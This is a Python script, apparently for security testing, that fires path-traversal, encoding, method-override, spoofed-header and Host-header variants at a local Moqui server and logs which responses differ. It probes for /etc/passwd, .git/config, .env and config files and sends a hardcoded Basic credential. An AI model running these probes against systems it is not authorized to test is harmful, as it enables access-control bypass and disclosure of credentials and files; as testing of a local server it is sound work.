# Request corpus (plan item 10): path, parameter, method and header variants against a local server, anonymous, with the
# raw request line kept as written. Each request and its status go to a JSONL file; a variant whose status differs from
# its base's is marked. Usage: python3 -I corpus.py <host> <port> <out.jsonl> [host-header ...]
import sys, json, ssl, socket, http.client, time
host, port, out = sys.argv[1], int(sys.argv[2]), sys.argv[3]
hosts = sys.argv[4:] or [None]
ctx = ssl._create_unverified_context()   # the local scratch server's self-signed certificate
def send(method, path, headers=None, body=None, host_header=None):
    c = http.client.HTTPSConnection(host, port, context=ctx, timeout=30)
    try:
        c.putrequest(method, path, skip_host=True, skip_accept_encoding=True)
        c.putheader('Host', host_header or f'{host}:{port}')
        for k, v in (headers or {}).items(): c.putheader(k, v)
        if body is not None: c.putheader('Content-Length', str(len(body)))
        c.endheaders(body)
        r = c.getresponse(); b = r.read()
        return r.status, r.getheader('Location') or '', len(b), b[:200].decode(errors='replace')
    except Exception as e:
        return 0, repr(e)[:150], 0, ''
    finally: c.close()
P = '/apps/system/Security/UserAccount'      # a screen that needs a sign-in
R = '/rest/s1/mantle/my/tasks'              # a REST GET that needs a sign-in
S = '/js/MoquiLib.js'                       # a static file
bases = {'screen': P, 'rest': R, 'static': S}
def variants(p):
    a, b = p.rsplit('/', 1)
    return {
        'trailing-slash': p + '/', 'double-slash': '/' + p, 'inner-double-slash': a + '//' + b, 'dot-segment': a + '/./' + b,
        'dotdot-back': a + '/x/../' + b, 'enc-dot': a + '/%2e/' + b, 'enc-dotdot': a + '/x/%2e%2e/' + b,
        'enc-slash': a + '%2f' + b, 'enc-slash-upper': a + '%2F' + b, 'semicolon': a + ';x=1/' + b, 'semicolon-end': p + ';.css',
        'ext-css': p + '.css', 'ext-js': p + '.js', 'upper': p.upper(), 'mixed': p[:2] + p[2:].swapcase(), 'nul': p + '%00',
        'enc-first': '/%' + format(ord(p[1]), '02x') + p[2:], 'backslash': p.replace('/', '\\', 2), 'tab': p + '%09',
        'overlong-dot': a + '/%c0%ae%c0%ae/' + b, 'unicode-dot': a + '/\uff0e\uff0e/' + b, 'question-slash': p + '?/../..',
        'hash': p + '#x', 'absolute-uri': f'https://{host}:{port}' + p,
    }
files = ['/MoquiConf.xml', '/apps.xml', '/webroot.xml', '/Login.xml', '/Login.html.fancy', '/README.md', '/error.xml',
         '/js/../apps.xml', '/js/%2e%2e/apps.xml', '/js/..%2fapps.xml', '/libs/MANIFEST.json', '/libs/NOTICES.md',
         '/js/../../../../../../etc/passwd', '/js/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd', '/js/..%2f..%2f..%2fwebroot.xml',
         '/css/../../../conf/MoquiDemoConf.xml', '/.git/config', '/runtime/conf/MoquiDemoConf.xml', '/../runtime/.env',
         '/health', '/metrics', '/dav/', '/git/', '/termws', '/notws', '/rest/s1/moqui/terminal', '/rest/e1/moqui.security.UserAccount',
         '/rest/m1/moqui.security.UserAccount', '/rest/s1/mantle/lookup?id=EX_JOHN_DOE', '/presenter', '/rum', '/assist', '/find',
         '/oauth/mcp', '/sso', '/emailOAuth', '/PublicShell', '/ChatKeys', '/Device', '/WebPush', '/qapps', '/assets/x',
         '/ssstatic/x', '/devstatic/x', '/apps/dev', '/apps/tools/Sql', '/apps/tools/Service/ServiceRun']
rows = []
with open(out, 'w') as f:
    def rec(kind, name, method, path, hh, headers=None, body=None, base=None):
        s, loc, n, head = send(method, path, headers, body, hh)
        row = {'host': hh or '', 'kind': kind, 'variant': name, 'method': method, 'path': path, 'headers': headers or {},
               'status': s, 'location': loc, 'bytes': n, 'base_status': base, 'differs': base is not None and s != base}
        f.write(json.dumps(row) + '\n'); f.flush(); time.sleep(0.05); return s
    for hh in hosts:
        for kind, p in bases.items():
            b = rec(kind, 'base', 'GET', p, hh)
            for name, v in variants(p).items(): rec(kind, name, 'GET', v, hh, base=b)
            for m in ['HEAD', 'OPTIONS', 'TRACE', 'PUT', 'DELETE', 'PATCH', 'PROPFIND', 'FOO']: rec(kind, 'method-' + m, m, p, hh, base=b)
            rec(kind, 'override-header', 'POST', p, hh, {'X-HTTP-Method-Override': 'GET', 'Content-Type': 'application/x-www-form-urlencoded'}, b'', base=b)
            rec(kind, 'method-param', 'POST', p + '?_method=GET', hh, {'Content-Type': 'application/x-www-form-urlencoded'}, b'', base=b)
            for hn, hv in [('X-Forwarded-For', '127.0.0.1'), ('CF-Connecting-IP', '127.0.0.1'), ('X-Real-IP', '127.0.0.1'),
                           ('X-Forwarded-Host', 'evil.example'), ('X-Original-URL', '/Login'), ('X-Rewrite-URL', '/Login'),
                           ('X-Forwarded-Proto', 'http'), ('Forwarded', 'for=127.0.0.1;host=evil.example;proto=http'),
                           ('Authorization', 'Basic am9obi5kb2U6bW9xdWk='), ('api_key', 'x'), ('login_key', 'x')]:
                rec(kind, 'header-' + hn, 'GET', p, hh, {hn: hv}, base=b)
            for q in ['?renderMode=json', '?renderMode=text', '?renderMode=csv', '?renderMode=xml', '?renderMode=pdf', '?lastStandalone=true',
                      '?pageNoLimit=true', '?pageSize=100000', '?renderMode=json&renderMode=html', '?moquiSessionToken=x&moquiSessionToken=y']:
                rec(kind, 'param' + q, 'GET', p + q, hh, base=b)
        for p in files: rec('file', 'probe', 'GET', p, hh)
        for hv in ['evil.example', 'localhost', '127.0.0.1', '[::1]', 'evil.example:8443', '127.0.0.1:8443@evil.example', '']:
            rec('host-header', 'Host=' + hv, 'GET', '/Login', hv or ' ')
print('done', out)
